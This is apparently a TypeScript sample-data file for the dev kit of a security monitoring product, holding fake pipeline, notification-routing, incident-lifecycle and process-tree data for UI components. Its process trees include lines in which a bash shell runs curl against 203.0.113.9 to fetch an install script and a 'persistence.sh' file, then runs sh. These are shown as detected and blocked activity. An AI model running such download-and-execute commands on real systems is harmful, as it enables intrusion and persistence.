// Realistic ILIOS sample data for the dev kit (`/dev/kit`). Not used by the product.

import { Bell, Bot, Database, Mail, Radio, ScrollText, ShieldAlert, Siren, Sparkles, Webhook } from 'lucide-react';
import type { FlowEdge, FlowNode } from '../../components/FlowDiagram';
import type { LifecycleStep } from '../../components/Lifecycle';
import type { TreeNode } from '../../components/TreeDiagram';

/** "How the system works": seven stages from the machine to the operator. */
export const PIPELINE_NODES: FlowNode[] = [
  { id: 'agents', label: 'Agents', sublabel: 'watch each machine', icon: Radio, value: 14, tone: 'ok', to: '/agents' },
  { id: 'ingest', label: 'Ingest', sublabel: 'events arrive signed', icon: Database, value: '2.4k/min', tone: 'ok' },
  { id: 'rules', label: 'Rules', sublabel: 'decide what is suspicious', icon: ScrollText, value: 48, to: '/rules' },
  { id: 'incidents', label: 'Incidents', sublabel: 'related alerts, grouped', icon: Siren, value: 3, tone: 'warn', to: '/incidents' },
  { id: 'ai', label: 'AI analysis', sublabel: 'explains and proposes', icon: Sparkles, value: 'Off', tone: 'off', action: { label: 'Set up', to: '/ai/providers' } },
  { id: 'approvals', label: 'Approvals', sublabel: 'you decide', icon: ShieldAlert, value: 2, tone: 'warn', to: '/approvals' },
  { id: 'notify', label: 'Notifications', sublabel: 'tell the right people', icon: Bell, tone: 'bad', value: '0 channels', action: { label: 'Set up', to: '/notifications' } },
];

export const PIPELINE_EDGES: FlowEdge[] = [
  { from: 'agents', to: 'ingest' },
  { from: 'rules', to: 'incidents', label: 'match' },
  { from: 'incidents', to: 'ai', dashed: true, label: 'optional' },
  { from: 'ai', to: 'approvals', dashed: true, muted: true },
];

export const SMALL_PIPELINE: FlowNode[] = [
  { id: 'a', label: 'Create token', icon: Bot, to: '/agents/enroll' },
  { id: 'b', label: 'Install agent', sublabel: 'on the machine' },
  { id: 'c', label: 'Approve', tone: 'ok', value: '1 waiting' },
];

/** Who is told about what: triggers → policies → channels. */
export const ROUTING_NODES: FlowNode[] = [
  { id: 't-crit', label: 'Critical incident', column: 0, tone: 'bad', value: 1 },
  { id: 't-high', label: 'High incident', column: 0, tone: 'warn', value: 2 },
  { id: 't-off', label: 'Agent offline', column: 0 },
  { id: 't-approval', label: 'Approval needed', column: 0, tone: 'warn', value: 2 },
  { id: 'p-oncall', label: 'On-call, immediately', column: 1, sublabel: 'any time of day' },
  { id: 'p-digest', label: 'Daily digest', column: 1, sublabel: '08:00', tone: 'off' },
  { id: 'p-unused', label: 'Weekend escalation', column: 1, sublabel: 'no triggers yet' },
  { id: 'c-mail', label: 'Email', column: 2, icon: Mail, tone: 'ok', to: '/notifications' },
  { id: 'c-hook', label: 'Webhook (chat)', column: 2, icon: Webhook, tone: 'bad', sublabel: 'last delivery failed', action: { label: 'Fix', to: '/notifications' } },
  { id: 'c-syslog', label: 'Syslog', column: 2, tone: 'off', action: { label: 'Set up', to: '/notifications' } },
];

export const ROUTING_EDGES: FlowEdge[] = [
  { from: 't-crit', to: 'p-oncall', label: 'always', tone: 'bad' },
  { from: 't-high', to: 'p-oncall' },
  { from: 't-high', to: 'p-digest', muted: true },
  { from: 't-off', to: 'p-digest', muted: true },
  { from: 't-approval', to: 'p-oncall', dashed: true },
  { from: 'p-oncall', to: 'c-mail' },
  { from: 'p-oncall', to: 'c-hook', tone: 'bad' },
  { from: 'p-digest', to: 'c-mail', muted: true },
];

/** Stress case: 30 nodes per column, every node of column 0 feeds two of column 1. */
export function manyNodes(n = 30): { nodes: FlowNode[]; edges: FlowEdge[] } {
  const nodes: FlowNode[] = [];
  const edges: FlowEdge[] = [];
  for (let i = 0; i < n; i++) {
    nodes.push({ id: `s${i}`, label: `Source ${i + 1}`, column: 0 });
    nodes.push({ id: `d${i}`, label: `Destination ${i + 1}`, column: 1, tone: i % 7 === 0 ? 'bad' : undefined });
    edges.push({ from: `s${i}`, to: `d${i}` }, { from: `s${i}`, to: `d${(i * 3 + 1) % n}`, muted: true });
  }
  return { nodes, edges };
}

export const PROCESS_TREE: TreeNode[] = [
  {
    id: 'systemd', label: 'systemd', meta: 'pid 1', children: [
      { id: 'sshd', label: 'sshd', meta: 'pid 811', children: [
        { id: 'sshd-s', label: 'sshd: deploy', meta: 'pid 3990', children: [
          { id: 'bash', label: 'bash', meta: 'pid 4021', tone: 'warn', highlight: true, badge: 'suspicious', to: '/processes?pid=4021', children: [
            { id: 'curl', label: 'curl http://203.0.113.9/x.sh', meta: 'pid 4030', tone: 'bad', badge: 'blocked' },
            { id: 'sh', label: 'sh -c …', meta: 'pid 4031' },
          ] },
        ] },
      ] },
      { id: 'cron', label: 'cron', meta: 'pid 640' },
      { id: 'agent', label: 'ilios-agent', meta: 'pid 702', tone: 'ok' },
    ],
  },
];

/** A large tree to exercise "Show N more" and the depth cap. */
export function bigTree(): TreeNode[] {
  const leaf = (p: string, n: number): TreeNode[] => Array.from({ length: n }, (_, i) => ({ id: `${p}-${i}`, label: `worker-${i + 1}`, meta: `pid ${9000 + i}` }));
  return [
    {
      id: 'srv', label: 'ilios-server', children: Array.from({ length: 40 }, (_, i) => ({
        id: `ag-${i}`, label: `agent-${String(i + 1).padStart(2, '0')}`, tone: i % 9 === 0 ? 'bad' : 'ok', children: leaf(`ag-${i}`, 8),
      })),
    },
  ];
}

export const INCIDENT_STEPS: LifecycleStep[] = [
  { id: 'detected', label: 'Detected', state: 'done', caption: 'rule R-17 · 09:12' },
  { id: 'triage', label: 'Triage', state: 'done', caption: 'by anna · 09:20' },
  { id: 'decide', label: 'Containment', state: 'current', caption: 'waiting for approval' },
  { id: 'verify', label: 'Verify', state: 'upcoming' },
  { id: 'closed', label: 'Closed', state: 'upcoming' },
];

export const FAILED_STEPS: LifecycleStep[] = [
  { id: 'enrol', label: 'Enrolled', state: 'done', caption: 'token used 10:02' },
  { id: 'cert', label: 'Certificate', state: 'failed', caption: 'rejected: clock skew 14 min' },
  { id: 'live', label: 'Reporting', state: 'upcoming' },
  { id: 'rules', label: 'Rules applied', state: 'skipped', caption: 'not needed' },
];

/** Long labels and meta: every row stays one line with an ellipsis (full text in the tooltip). */
export const LONG_LABEL_TREE: TreeNode[] = [
  {
    id: 'l-root', label: 'ilios-agent-supervisor --config /etc/ilios/agent.d/production-eu-west.toml', meta: 'pid 702 · uid 0 · /usr/lib/ilios/bin/ilios-agent-supervisor', children: [
      { id: 'l-curl', label: 'curl --silent --show-error --output /tmp/.cache/x11/persistence.sh http://203.0.113.9/a/very/long/path/install.sh', meta: 'pid 4030', tone: 'bad', badge: 'blocked' },
      { id: 'l-short', label: 'sh -c …', meta: 'pid 4031' },
      { id: 'l-deep', label: 'python3 /home/deploy/releases/2026-12-20/scripts/rotate-credentials-and-restart-everything.py', meta: 'pid 4040', children: [
        { id: 'l-leaf', label: 'a-leaf-with-a-label-that-is-much-too-long-to-fit-in-a-narrow-frame-without-wrapping', meta: 'pid 4041' },
      ] },
    ],
  },
];

/** A failed step and a current step both carry a `next`: the failed one is shown. */
export const FAILED_AND_CURRENT: LifecycleStep[] = [
  { id: 'enrol', label: 'Enrolled', state: 'done', caption: 'token used 10:02' },
  { id: 'approve', label: 'Approval', state: 'current', caption: 'waiting', next: 'Approve the host.' },
  { id: 'cert', label: 'Certificate', state: 'failed', caption: 'rejected: clock skew 14 min', next: 'Fix the machine clock, then retry.' },
  { id: 'live', label: 'Reporting', state: 'upcoming' },
];
